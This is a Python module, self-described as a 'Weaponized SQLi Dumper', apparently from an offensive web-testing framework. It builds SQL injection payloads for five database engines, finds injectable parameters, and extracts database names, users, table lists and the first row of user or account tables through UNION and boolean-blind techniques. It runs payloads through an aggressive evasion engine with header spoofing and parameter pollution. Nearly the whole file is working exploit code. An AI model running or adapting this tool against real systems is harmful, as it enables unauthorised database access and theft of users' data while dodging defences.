#!/usr/bin/env python3
"""TànPhá V7.8 — Weaponized SQLi Dumper (Oracle + Anti-Reflection Hardened)."""

import html
import random
import re
import time
from urllib.parse import urlparse, parse_qsl, urlencode, urlunparse

from modules.base import BaseModule
from core.context import TargetContext, Evidence, Finding
from core.verification import VerificationResult, VerificationStatus

from core.evasion_engine import EvasionEngine
from network.config import EvasionLevel

# ============================================================
# Payload Builders
# ============================================================
class PayloadBuilder:
    name = "base"
    needs_dual = False
    def length_sql(self, sub): raise NotImplementedError
    def char_sql(self, sub, pos): raise NotImplementedError
    def db_sql(self): raise NotImplementedError
    def user_sql(self): raise NotImplementedError
    def version_sql(self): raise NotImplementedError
    def tables_agg_sql(self): raise NotImplementedError
    def columns_agg_sql(self, table): raise NotImplementedError
    def cell_sql(self, table, column, row_idx): raise NotImplementedError
    def comment(self): return "-- -"

class MySQLBuilder(PayloadBuilder):
    name = "mysql"
    def length_sql(self, sub): return f"LENGTH(({sub}))"
    def char_sql(self, sub, pos): return f"ASCII(SUBSTRING(({sub}),{pos},1))"
    def db_sql(self): return "database()"
    def user_sql(self): return "user()"
    def version_sql(self): return "version()"
    def tables_agg_sql(self): return "(SELECT group_concat(table_name SEPARATOR 0x7c7c7c) FROM information_schema.tables WHERE table_schema=database())"
    def columns_agg_sql(self, table):
        return f"(SELECT group_concat(column_name SEPARATOR 0x7c7c7c) FROM information_schema.columns WHERE table_schema=database() AND table_name=0x{table.encode().hex()})"
    def cell_sql(self, table, column, row_idx):
        return f"(SELECT `{column}` FROM `{table}` LIMIT 1 OFFSET {row_idx})"
    def comment(self): return "#"

class PostgreSQLBuilder(PayloadBuilder):
    name = "postgresql"
    def length_sql(self, sub): return f"LENGTH(CAST(({sub}) AS TEXT))"
    def char_sql(self, sub, pos): return f"ASCII(SUBSTRING(CAST(({sub}) AS TEXT),{pos},1))"
    def db_sql(self): return "current_database()"
    def user_sql(self): return "current_user"
    def version_sql(self): return "version()"
    def tables_agg_sql(self):
        return "(SELECT string_agg(table_name::text, '|||') FROM information_schema.tables WHERE table_schema='public')"
    def columns_agg_sql(self, table):
        return f"(SELECT string_agg(column_name::text, '|||') FROM information_schema.columns WHERE table_schema='public' AND table_name='{table}')"
    def cell_sql(self, table, column, row_idx):
        return f"(SELECT CAST(\"{column}\" AS TEXT) FROM \"{table}\" LIMIT 1 OFFSET {row_idx})"
    def comment(self): return "-- -"

class MSSQLBuilder(PayloadBuilder):
    name = "mssql"
    def length_sql(self, sub): return f"LEN(CAST(({sub}) AS NVARCHAR(MAX)))"
    def char_sql(self, sub, pos): return f"ASCII(SUBSTRING(CAST(({sub}) AS NVARCHAR(MAX)),{pos},1))"
    def db_sql(self): return "DB_NAME()"
    def user_sql(self): return "SYSTEM_USER"
    def version_sql(self): return "@@version"
    def tables_agg_sql(self):
        return "(SELECT STRING_AGG(name, '|||') FROM sys.tables)"
    def columns_agg_sql(self, table):
        return f"(SELECT STRING_AGG(c.name, '|||') FROM sys.columns c JOIN sys.tables t ON c.object_id=t.object_id WHERE t.name='{table}')"
    def cell_sql(self, table, column, row_idx):
        return f"(SELECT CAST([{column}] AS NVARCHAR(MAX)) FROM [{table}] ORDER BY (SELECT NULL) OFFSET {row_idx} ROWS FETCH NEXT 1 ROWS ONLY)"
    def comment(self): return "-- -"

class SQLiteBuilder(PayloadBuilder):
    name = "sqlite"
    def length_sql(self, sub): return f"LENGTH(({sub}))"
    def char_sql(self, sub, pos): return f"UNICODE(SUBSTR(({sub}),{pos},1))"
    def db_sql(self): return "'main'"
    def user_sql(self): return "'sqlite'"
    def version_sql(self): return "sqlite_version()"
    def tables_agg_sql(self):
        return "(SELECT group_concat(name, '|||') FROM sqlite_master WHERE type='table')"
    def columns_agg_sql(self, table):
        return f"(SELECT group_concat(name, '|||') FROM pragma_table_info('{table}'))"
    def cell_sql(self, table, column, row_idx):
        return f"(SELECT \"{column}\" FROM \"{table}\" LIMIT 1 OFFSET {row_idx})"
    def comment(self): return "-- -"

class OracleBuilder(PayloadBuilder):
    """Oracle SQLi: uses LISTAGG, user_tables, and FROM dual for standalone SELECT."""
    name = "oracle"
    needs_dual = True

    def length_sql(self, sub): return f"LENGTH({sub})"
    def char_sql(self, sub, pos): return f"ASCII(SUBSTR({sub}, {pos}, 1))"
    def db_sql(self): return "SYS_CONTEXT('USERENV', 'DB_NAME')"
    def user_sql(self): return "USER"
    def version_sql(self): return "(SELECT banner FROM v$version WHERE ROWNUM=1)"
    def tables_agg_sql(self):
        return "(SELECT LISTAGG(table_name, '|||') WITHIN GROUP (ORDER BY table_name) FROM user_tables)"
    def columns_agg_sql(self, table):
        return f"(SELECT LISTAGG(column_name, '|||') WITHIN GROUP (ORDER BY column_name) FROM user_tab_columns WHERE table_name='{table.upper()}')"
    def cell_sql(self, table, column, row_idx):
        if row_idx == 0:
            return f"(SELECT {column} FROM {table} WHERE ROWNUM=1)"
        return f"(SELECT {column} FROM (SELECT {column}, ROWNUM AS rn FROM {table}) WHERE rn={row_idx+1})"
    def comment(self): return "-- -"

BUILDERS = {
    "mysql": MySQLBuilder(),
    "postgresql": PostgreSQLBuilder(),
    "mssql": MSSQLBuilder(),
    "sqlite": SQLiteBuilder(),
    "oracle": OracleBuilder(),
}
FALLBACK_ORDER = ["postgresql", "mysql", "oracle", "mssql", "sqlite"]

# ============================================================
# Core Dumper
# ============================================================
class SQLiDumper:
    PREFIXES = ["'", "')", "-1"]
    MAX_DB_LEN = 40
    MAX_USER_LEN = 40
    MAX_TABLES_AGG_LEN = 200
    MAX_COLS_AGG_LEN = 200
    MAX_CELL_LEN = 60
    MAX_TABLES = 10
    MAX_COLUMNS = 10

    UNION_VARIANTS = [
        "UNION SELECT",
        "UNION ALL SELECT",
        "UNION DISTINCT SELECT",
    ]

    def __init__(self, http_client, auth_checker, base_url, param, method="GET", timeout=20, dbms_hint=None):
        self.http = http_client
        self.auth = auth_checker
        self.base_url = base_url
        self.param = param
        self.method = method.upper()
        self.timeout = timeout
        self.dbms = dbms_hint
        self.builder = None
        self.prefix = "'"
        self.true_len = 0
        self.false_len = 0
        self.request_count = 0
        self.use_hpp = False
        self.evasion = EvasionEngine(level=EvasionLevel.AGGRESSIVE, db_type="mysql")

    def _post_url(self):
        p = urlparse(self.base_url)
        return urlunparse((p.scheme, p.netloc, p.path, "", "", ""))

    def _get_url(self, payload):
        p = urlparse(self.base_url)
        q = dict(parse_qsl(p.query, keep_blank_values=True))
        q[self.param] = payload
        return urlunparse((p.scheme, p.netloc, p.path, p.params, urlencode(q, safe="/*"), p.fragment))

    def _get_url_hpp(self, payload):
        p = urlparse(self.base_url)
        q = list(parse_qsl(p.query, keep_blank_values=True))
        q.append((self.param, payload))
        return urlunparse((p.scheme, p.netloc, p.path, p.params, urlencode(q, safe="/*"), p.fragment))

    def _send(self, payload, use_hpp=False):
        if self.http is None: return None
        self.request_count += 1
        
        mutated_payload = self.evasion.obfuscate_payload(payload, "sqli")
        headers = {"Referer": self.base_url}
        headers.update(self.evasion.get_spoofed_headers())
        
        try:
            if self.method == "POST":
                data = {self.param: mutated_payload, "Submit": "Submit"}
                res = self.http.request("POST", self._post_url(), data=data, headers=headers, 
                                       auth_checker=self.auth, bypass_mutation=True, timeout=self.timeout)
            else:
                url = self._get_url_hpp(mutated_payload) if use_hpp else self._get_url(mutated_payload)
                res = self.http.request("GET", url, target_param=self.param,
                                       auth_checker=self.auth, bypass_mutation=True, timeout=self.timeout)
            return res.response if res and res.response is not None else None
        except Exception:
            return None

    # ============ UNION PATH ============
    def _find_column_count(self, builder):
        prev_ok = True
        for n in range(1, 11):
            payload = f"{self.prefix} ORDER BY {n} {builder.comment()}"
            r = self._send(payload)
            if r is None: break
            ok = r.status_code < 400
            if prev_ok and not ok:
                return n - 1
            prev_ok = ok
        
        false_r = self._send(f"{self.prefix} OR 1=2 {builder.comment()}")
        if false_r is None: return 0
        false_len = len(false_r.text)
        
        dual = " FROM dual" if builder.needs_dual else ""
        for n in range(1, 11):
            nulls = ",".join(["NULL"] * n)
            payload = f"{self.prefix} UNION SELECT {nulls}{dual} {builder.comment()}"
            r = self._send(payload)
            if r is None: continue
            if r.status_code < 400 and abs(len(r.text) - false_len) > 300:
                return n
        return 0

    def _test_union_execution(self, builder, variant, col_count, col_pos):
        ms = "TS" + str(random.randint(1000, 9999))
        me = "TE"
        
        if builder.name == "mysql":
            wrapped = f"concat('{ms}', '1', '{me}')"
        elif builder.name == "mssql":
            wrapped = f"('{ms}' + '1' + '{me}')"
        else:
            wrapped = f"('{ms}' || '1' || '{me}')"
            
        cols = ["NULL"] * col_count
        cols[col_pos] = wrapped
        dual = " FROM dual" if builder.needs_dual else ""
        payload = f"{self.prefix} {variant} {','.join(cols)}{dual} {builder.comment()}"
        
        r = self._send(payload, use_hpp=False)
        if r is not None and r.status_code < 400:
            body = html.unescape(r.text or "")
            if f"{ms}1{me}" in body:
                self.use_hpp = False
                return True
                
        r = self._send(payload, use_hpp=True)
        if r is not None and r.status_code < 400:
            body = html.unescape(r.text or "")
            if f"{ms}1{me}" in body:
                self.use_hpp = True
                return True
        return False

    def _try_union(self, builder):
        col_count = self._find_column_count(builder)
        if col_count == 0:
            print(f"    [-] Column count detection failed")
            return None, 0, -1
        
        print(f"    [+] Column count: {col_count}")
        
        for variant in self.UNION_VARIANTS:
            for pos in range(col_count):
                if self._test_union_execution(builder, variant, col_count, pos):
                    print(f"    [+] UNION works: {variant!r} at col {pos}/{col_count}")
                    return variant, col_count, pos
        return None, 0, -1

    def _union_extract(self, builder, expr, variant, col_count, col_pos):
        ms = "MS" + str(int(time.time() * 1000))[-6:]
        me = "ME"
        
        if builder.name == "postgresql":
            wrapped = f"('{ms}' || COALESCE(CAST(({expr}) AS TEXT), 'NULL') || '{me}')"
        elif builder.name == "mysql":
            wrapped = f"concat('{ms}', COALESCE(CAST(({expr}) AS CHAR), 'NULL'), '{me}')"
        elif builder.name == "mssql":
            wrapped = f"('{ms}' + COALESCE(CAST(({expr}) AS NVARCHAR(MAX)), 'NULL') + '{me}')"
        elif builder.name == "oracle":
            wrapped = f"('{ms}' || COALESCE(TO_CHAR(({expr})), 'NULL') || '{me}')"
        else:
            wrapped = f"('{ms}' || COALESCE(CAST(({expr}) AS TEXT), 'NULL') || '{me}')"
        
        cols = ["NULL"] * col_count
        cols[col_pos] = wrapped
        dual = " FROM dual" if builder.needs_dual else ""
        payload = f"{self.prefix} {variant} {','.join(cols)}{dual} {builder.comment()}"
        
        r = self._send(payload, use_hpp=self.use_hpp)
        if r is None: return None
        
        body = html.unescape(r.text or "")
        i = body.find(ms)
        if i < 0: return None
        j = body.find(me, i + len(ms))
        if j < 0: return None
        
        result = body[i + len(ms):j]
        
        # Anti-reflection checks
        if expr in result: return None
        if any(kw in result for kw in ("COALESCE", "||", "CAST", "TO_CHAR", "concat")):
            return None
        # Oracle error detection
        if "ORA-" in result or "ORA-" in result[:20]:
            return None
        
        return result

    def _dump_union(self, builder, variant, col_count, text_col):
        print(f"    [*] Extracting via UNION")
        info = {}
        
        v = self._union_extract(builder, builder.db_sql(), variant, col_count, text_col)
        if v and v != "NULL":
            info["db"] = v
            print(f"    [+] db: {v!r}")
        
        v = self._union_extract(builder, builder.user_sql(), variant, col_count, text_col)
        if v and v != "NULL":
            info["user"] = v
            print(f"    [+] user: {v!r}")
        
        # Version (best-effort)
        try:
            ver_expr = builder.version_sql()
            v = self._union_extract(builder, ver_expr, variant, col_count, text_col)
            if v and v != "NULL":
                info["version"] = v
                print(f"    [+] version: {v!r}")
        except NotImplementedError:
            pass
        except Exception:
            pass
        
        v = self._union_extract(builder, builder.tables_agg_sql(), variant, col_count, text_col)
        if v and v != "NULL":
            tables = [t for t in v.split("|||") if t][:self.MAX_TABLES]
            info["tables"] = tables
            print(f"    [+] tables: {tables}")
            
            target = next((t for t in tables if t.lower().startswith(("users", "user", "accounts", "members"))), tables[0] if tables else None)
            if target:
                v = self._union_extract(builder, builder.columns_agg_sql(target), variant, col_count, text_col)
                if v and v != "NULL":
                    cols = [c for c in v.split("|||") if c][:self.MAX_COLUMNS]
                    info[f"columns_{target}"] = cols
                    print(f"    [+] {target}.columns: {cols}")
                    
                    if cols:
                        row = {}
                        for col in cols[:3]:
                            v = self._union_extract(builder, builder.cell_sql(target, col, 0), variant, col_count, text_col)
                            if v and v != "NULL":
                                row[col] = v
                                print(f"    [+] {col} = {v!r}")
                        if row:
                            info[f"row_{target}_0"] = row
        
        return info

    # ============ BOOLEAN-BLIND PATH ============
    def _capture_baseline(self, builder):
        ts, fs = [], []
        for i in range(3):
            r_t = self._send(f"{self.prefix} OR 1=1 {builder.comment()}")
            r_f = self._send(f"{self.prefix} OR 1=2 {builder.comment()}")
            if r_t is None or r_f is None:
                if i == 2: return False
                continue
            if r_t.status_code >= 400 or r_f.status_code >= 400:
                if i == 2: return False
                continue
            ts.append(len(r_t.text))
            fs.append(len(r_f.text))
        if not ts or not fs: return False
        self.true_len = sum(ts) // len(ts)
        self.false_len = sum(fs) // len(fs)
        gap = abs(self.true_len - self.false_len)
        if gap < 500: return False
        for s in ts:
            if abs(s - self.true_len) > self.true_len * 0.05: return False
        for s in fs:
            if abs(s - self.false_len) > self.false_len * 0.05: return False
        return True

    def _is_true(self, r):
        if r is None or r.status_code >= 400: return None
        actual = len(r.text)
        gap = abs(self.true_len - self.false_len)
        if gap < 100: return None
        dt, df = abs(actual - self.true_len), abs(actual - self.false_len)
        if dt > gap * 0.55 and df > gap * 0.55: return None
        return dt < df

    def _bool_test(self, expr, builder):
        payload = f"{self.prefix} OR ({expr}) {builder.comment()}"
        for attempt in range(2):
            r = self._send(payload)
            if r is None or r.status_code >= 400:
                if attempt == 0: time.sleep(0.5); continue
                return None
            return self._is_true(r)
        return None

    def _extract_int(self, sub, builder, max_val=10000):
        low, high = 0, max_val
        while low < high:
            mid = (low + high + 1) // 2
            res = self._bool_test(f"({sub})>={mid}", builder)
            if res is True: low = mid
            elif res is False: high = mid - 1
            else: return None
        return low

    def _extract_char(self, sub, pos, builder):
        low, high = 32, 126
        while low < high:
            mid = (low + high) // 2
            res = self._bool_test(f"{builder.char_sql(sub, pos)}>{mid}", builder)
            if res is True: low = mid + 1
            elif res is False: high = mid
            else: return None
        return chr(low) if 32 <= low <= 126 else ""

    def _extract_string(self, sub, builder, max_len=100, label="", allow_partial=False):
        length = self._extract_int(builder.length_sql(sub), builder, max_len)
        if length is None or length <= 0 or length > max_len:
            print(f"    [-] {label}: length={length}")
            return ""
        print(f"    [*] {label}: len={length}")
        res = ""
        for pos in range(1, length + 1):
            c = self._extract_char(sub, pos, builder)
            if c is None:
                time.sleep(0.5)
                c = self._extract_char(sub, pos, builder)
            if c is None:
                if allow_partial: return res
                return ""
            if not c:
                if pos == length: break
                if allow_partial: return res
                return ""
            res += c
            if pos % 10 == 0 or pos == length:
                print(f"        [{pos}/{length}] {res!r}")
        return res

    def _dump_boolean(self, builder):
        info = {}
        print(f"    [*] extracting db...")
        db = self._extract_string(builder.db_sql(), builder, self.MAX_DB_LEN, "db")
        if db: info["db"] = db; print(f"    [+] db: {db!r}")
        print(f"    [*] extracting user...")
        user = self._extract_string(builder.user_sql(), builder, self.MAX_USER_LEN, "user")
        if user: info["user"] = user; print(f"    [+] user: {user!r}")
        print(f"    [*] enumerating tables...")
        ta = self._extract_string(builder.tables_agg_sql(), builder, self.MAX_TABLES_AGG_LEN, "tables")
        if ta:
            tables = [t for t in ta.split("|||") if t][:self.MAX_TABLES]
            info["tables"] = tables
            print(f"    [+] tables: {tables}")
            target = next((t for t in tables if t.lower().startswith(("users", "user", "accounts"))), tables[0] if tables else None)
            if target:
                ca = self._extract_string(builder.columns_agg_sql(target), builder, self.MAX_COLS_AGG_LEN, f"{target}.columns")
                if ca:
                    cols = [c for c in ca.split("|||") if c][:self.MAX_COLUMNS]
                    info[f"columns_{target}"] = cols
                    print(f"    [+] {target}.columns: {cols}")
                    if cols:
                        row = {}
                        for col in cols[:3]:
                            val = self._extract_string(builder.cell_sql(target, col, 0), builder, self.MAX_CELL_LEN, f"{target}.{col}[0]", allow_partial=True)
                            if val:
                                row[col] = val
                                print(f"    [+] {col} = {val!r}")
                        if row: info[f"row_{target}_0"] = row
        return info

    # ============ ORCHESTRATOR ============
    def try_dialect(self, builder_name, prefix):
        builder = BUILDERS[builder_name]
        self.prefix = prefix
        self.evasion.db_type = builder_name
        self.use_hpp = False  # Reset
        print(f"[*] Try {builder_name} (prefix={prefix!r})")

        # Step 1: Try UNION (fastest)
        variant, col_count, text_col = self._try_union(builder)
        if variant:
            info = self._dump_union(builder, variant, col_count, text_col)
            if info:  # Any data is enough
                return self._package(builder, info, "UNION_FAST")
            print(f"    [!] UNION worked but dump failed (reflection), falling back")

        # Step 2: Boolean-blind
        print(f"[*] Falling back to boolean-blind (SLOW)...")
        if not self._capture_baseline(builder):
            print(f"[-] {builder_name}: boolean oracle failed")
            return None
        print(f"[+] {builder_name}: CONFIRMED (T={self.true_len}, F={self.false_len})")
        info = self._dump_boolean(builder)
        if not info: return None
        return self._package(builder, info, "BOOLEAN_BLIND")

    def _package(self, builder, info, technique):
        print(f"\n[*] Total requests: {self.request_count}")
        print(f"[*] Technique: {technique}")
        summary = ", ".join(f"{k}={v}" for k, v in info.items() if not isinstance(v, (list, dict)))
        text = f"SQLi confirmed via {self.method} param={self.param} ({technique}). Extracted: {summary}"
        if "tables" in info: text += f" tables={info['tables']}"
        return {"dbms": builder.name, "method": self.method, "param": self.param, "info": info, "tables": info.get("tables", []), "target": None, "columns": [], "data": [], "evidence_text": text, "technique": technique}

    def run(self):
        for prefix in self.PREFIXES:
            for name in FALLBACK_ORDER:
                result = self.try_dialect(name, prefix)
                if result: return result
        return None

# ============================================================
# Framework Adapter
# ============================================================
class SQLiDumperModule(BaseModule):
    name = "SQLiDumper"
    module_id = "sqli_dump"
    version = "7.8 (oracle-hardened)"
    vulnerability_class = "SQL_INJECTION"
    default_impact = "DATABASE_ACCESS"
    default_privilege = "LIMITED"

    COMMON_PARAMS = ["id", "user_id", "uid", "user", "cat", "category", "article", "post", "page", "q"]
    NON_INJECTABLE = ("csrf", "token", "submit", "answer", "button", "s")
    MAX_TRIES = 3

    def _param_candidates(self, context):
        discovered = [p for p in (context.discovery.parameters or []) if p and p.lower() not in self.NON_INJECTABLE]
        ordered = discovered[:]
        for p in self.COMMON_PARAMS:
            if p not in ordered: ordered.append(p)
        return ordered

    def _methods(self, context):
        first = (getattr(context.discovery, "form_method", "") or "GET").upper()
        if first not in ("GET", "POST"): first = "GET"
        return [first, "POST" if first == "GET" else "GET"]

    def _dumper(self, context, method, param, checker, dbms_hint=None):
        return SQLiDumper(http_client=context.http_client, auth_checker=checker, base_url=context.target.base_url, param=param, method=method, dbms_hint=dbms_hint)

    def can_run(self, context: TargetContext) -> bool:
        return bool(context.target.base_url)

    def assess(self, context: TargetContext, scope_checker=None):
        print("=== TànPhá SQLi Dumper v7.8 (Oracle) ===")
        params = self._param_candidates(context)
        methods = self._methods(context)
        tries = 0
        for method in methods:
            for param in params:
                if tries >= self.MAX_TRIES: break
                tries += 1
                d = self._dumper(context, method, param, scope_checker)
                print(f"  --> try {method} param={param!r}")
                result = d.run()
                if not result: continue
                text = result["evidence_text"]
                print(f"[*] Total requests: {d.request_count}")
                return [Evidence(
                    attempt_id="sqli_dump", module_id=self.module_id, module_version=self.version,
                    location=context.target.base_url, parameter=param, outcome="DUMP_SUCCESS",
                    reason_code=result["technique"], reason_detail=text,
                    confidence=0.90, evidence_text=text,
                    assess_payload=f"method={method};param={param};dbms={result['dbms']};tech={result['technique']}",
                    baseline_reference=f"{method}:{param}:{result['dbms']}:{d.prefix}",
                )]
        print("[-] sqli_dump: all combinations failed.")
        return []

    def verify(self, context: TargetContext, evidence: Evidence, scope_checker=None) -> VerificationResult:
        ref = evidence.baseline_reference or "GET:id:postgresql:'"
        parts = ref.split(":")
        method = parts[0] if len(parts) > 0 else "GET"
        param = parts[1] if len(parts) > 1 else (evidence.parameter or "id")
        dbms = parts[2] if len(parts) > 2 else "postgresql"
        prefix = parts[3] if len(parts) > 3 else "'"
        d = self._dumper(context, method, param, scope_checker, dbms_hint=dbms)
        d.prefix = prefix
        builder = BUILDERS.get(dbms)
        if builder and d._capture_baseline(builder):
            return VerificationResult(status=VerificationStatus.VALIDATED, confidence=0.90, reason_code="SQLI_CONFIRMED", reason_detail=f"Baseline re-confirmed", verify_payload=f"method={method};param={param};dbms={dbms}")
        return VerificationResult(status=VerificationStatus.REJECTED, confidence=0.0, reason_code="BASELINE_FAILED", reason_detail=f"Re-test failed.", verify_payload="")

    def exploit(self, context: TargetContext, finding: Finding):
        return []
